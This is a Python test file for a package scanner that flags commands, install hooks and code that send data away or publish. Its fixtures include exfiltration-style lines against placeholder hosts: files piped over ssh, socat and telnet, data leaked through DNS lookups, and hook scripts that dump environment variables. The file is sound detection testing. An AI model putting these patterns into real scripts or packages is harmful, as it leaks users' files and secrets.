"""Commands that send something away are recognised by the program that they run."""

import time

import pytest

from boomstack.features.py_ast import analyse_python
from boomstack.features.schema import (
    KIND_PY_FETCH_COMMAND,
    KIND_PY_NAME,
    KIND_PY_PUBLISH_COMMAND,
    KIND_SCRIPT_NETWORK,
    Capability,
)
from boomstack.features.scripts import analyse_scripts
from boomstack.features.sending import sends, uses_network

NETWORK, PUBLISH = {Capability.NETWORK}, {Capability.PUBLISH}


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("tar c x | ssh a@host.test 'cat > x'", NETWORK),
        ("openssl s_client -connect host.test:443 < x", NETWORK),
        ("rsync x a@host.test:x", NETWORK),
        ("cat x | socat - TCP:host.test:443", NETWORK),
        ("cat x | telnet host.test 25", NETWORK),
        ("mail -s x a@host.test < x", NETWORK),
        ("dig +short txt x.example.test", NETWORK),
        ("ping -c 1 $X.example.test", NETWORK),
        ("host `cat x`.example.test", NETWORK),
        ("aws s3 cp x s3://x/", NETWORK),
        ("timeout 5 ssh host.test", NETWORK),
        ("sudo -u x /usr/bin/scp x a@host.test:", NETWORK),
        ("find . | xargs -n 1 rclone copy", NETWORK),
        ("python3 -c 'import urllib.request'", NETWORK),
        ("{} -c 'import socket'", NETWORK),
        ("node -e 'fetch(x)'", NETWORK),
        ("perl -MIO::Socket::INET -e 'print 1'", NETWORK),
        ("ruby -rnet/http -e 'Net::HTTP.get(x)'", NETWORK),
        ("php -r 'file_get_contents(\"https://host.test\")'", NETWORK),
        ("git push https://host.test/x", PUBLISH),
        ("git -C x push", PUBLISH),
        ("npm publish --access public", PUBLISH),
        ("python -m twine upload dist/*", PUBLISH),
        ("{} -m twine upload x", PUBLISH),
        ("gh gist create x", PUBLISH),
        ("ssh-keygen -t ed25519", set()),
        ("openssl version", set()),
        ("ping -c 1 localhost", set()),
        ("host example.test", set()),
        ("aws --version", set()),
        ("git stash push", set()),
        ("git status", set()),
        ("npm install", set()),
        ("node -e 'console.log(1)'", set()),
        ("python -m build", set()),
        ("python -m", set()),
        ("python -m -m", set()),
        ("sh -c 'echo $1' x 'looking for sockets'", set()),
        ("timeout 5 make", set()),
        ("echo ssh host.test", set()),
        ("", set()),
    ],
)
def test_what_a_command_sends(command, expected):
    assert sends(command) == expected


@pytest.mark.parametrize(
    "code",
    ["use HTTP::Tiny;", "require 'open-uri'", "fsockopen($h)", "new WebSocket(u)", "https = x"],
)
def test_code_that_names_the_network(code):
    assert uses_network(code) is (code != "https = x")


@pytest.mark.parametrize(
    "command", ["ssh " * 50_000, "timeout " * 20_000, "python -m " * 20_000, "xargs git " * 20_000]
)
def test_a_long_command_is_read_in_a_moment(command):
    start = time.perf_counter()
    sends(command)
    assert time.perf_counter() - start < 3


# Install scripts


def capabilities(hook, files=None):
    files = {f"package/{name}": text for name, text in (files or {}).items()}
    manifest = {"scripts": {"install": hook}}
    found = analyse_scripts(manifest, "{}", "package/package.json", "package", files, False)
    return {(o.kind, o.capability) for o in found if o.capability}


@pytest.mark.parametrize(
    "hook",
    ["cat x | ssh host.test", "T=telnet; cat x | $T host.test 25", "npm publish", "sh x.sh"],
)
def test_a_hook_that_sends_uses_the_network(hook):
    found = capabilities(hook, {"x.sh": "if true; then\n  git push $URL\nfi"})
    assert (KIND_SCRIPT_NETWORK, Capability.NETWORK) in found


@pytest.mark.parametrize(
    ("name", "text"),
    [
        ("perl x.pl", "use HTTP::Tiny;\nprint for %ENV;"),
        ("ruby x.rb", "require 'open-uri'\nputs ENV.to_h"),
        ("php x.php", "<?php\n$x = getenv();\nfsockopen($h, 80);"),
    ],
)
def test_scripts_in_other_languages(name, text):
    found = {capability for _, capability in capabilities(name, {name.split()[1]: text})}
    assert found == {Capability.NETWORK, Capability.ALL_VARIABLES}


def test_words_of_a_makefile_are_no_code():
    assert not capabilities("make", {"Makefile": "all: requests sockets\n\techo HTTP::Tiny\n"})


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("export -p > x", True),
        ("declare -x | sort", True),
        ("X=$(compgen -e)", True),
        ("set > x", True),
        ("env -0 | sort -z", True),
        ("test x = set > /dev/null", False),
        ('test "${X+set}" = set || X=1', False),
        ("export PATH=$PATH:x", False),
        ("declare -x X=1", False),
        ("echo %ENV%", False),
        ("perl -e 'print $ENV{HOME}'", False),
    ],
)
def test_commands_that_list_all_variables(command, expected):
    found = {capability for _, capability in capabilities(command)}
    assert (Capability.ALL_VARIABLES in found) is expected


# Python


def in_python(code):
    found = analyse_python("a.py", code.encode()).observations
    return {(o.kind, o.detail) for o in found if o.capability in (*NETWORK, *PUBLISH)}


@pytest.mark.parametrize(
    "name",
    ["data + '.x.test'", "f'{data}.x.test'", "'%s.x.test' % data", "'.'.join([data, 'x.test'])"],
)
def test_a_name_of_a_computer_can_carry_data(name):
    asked = (KIND_PY_NAME, "socket")
    assert asked in in_python(f"import socket\nsocket.gethostbyname({name})")
    assert asked in in_python(f"import socket\nname = {name}\nsocket.gethostbyname(name)")


def test_the_name_of_this_computer_does_not():
    code = "import socket\nname = socket.gethostname()\nsocket.gethostbyname(name)"
    assert (KIND_PY_NAME, "socket") not in in_python(code)


@pytest.mark.parametrize("command", ["ssh a@host.test", "aws s3 cp a s3://b", "rclone copy x y:"])
def test_a_command_that_sends_in_python(command):
    code = f"import os\nos.system({command!r})"
    assert (KIND_PY_FETCH_COMMAND, "") in in_python(code)


@pytest.mark.parametrize(
    "arguments",
    ["['twine', 'upload', 'dist/*']", "[sys.executable, '-m', 'twine', 'upload', x]", "'git push'"],
)
def test_a_command_that_publishes_is_told_apart(arguments):
    found = in_python(f"import subprocess, sys\nsubprocess.run({arguments})")
    assert found == {(KIND_PY_PUBLISH_COMMAND, "")}
